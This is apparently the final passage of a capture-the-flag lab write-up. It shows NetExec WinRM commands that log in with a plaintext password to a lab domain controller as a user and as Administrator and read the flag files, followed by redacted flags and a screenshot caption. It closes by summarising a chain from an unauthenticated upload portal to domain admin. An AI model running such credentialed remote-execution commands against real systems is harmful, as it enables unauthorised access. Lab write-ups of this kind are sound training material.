nxc winrm 10.0.27.87 -u oscar.m -p 'Shadowgate2!2026' -d shadowgate.local -x "type C:\Users\oscar.m\Desktop\user.txt"
nxc winrm 10.0.27.87 -u Administrator -p 'Shadowgate2!2026' -d shadowgate.local -x "type C:\Users\Administrator\Desktop\root.txt"
```

<pre>
user.txt: <USER_FLAG_REDACTED>
root.txt: <ROOT_FLAG_REDACTED>
</pre>

<p align="center">
  <img src="images/31-final-user-and-root-flags.png" width="1400" alt="Final verification showing the user.txt flag read as oscar.m and the root.txt flag read as Administrator">
  <br>
  <sub><i>Final verification: user.txt read as oscar.m and root.txt read as Administrator.</i></sub>
</p>

That completed the chain from the unauthenticated upload portal to domain Administrator access and both flags.
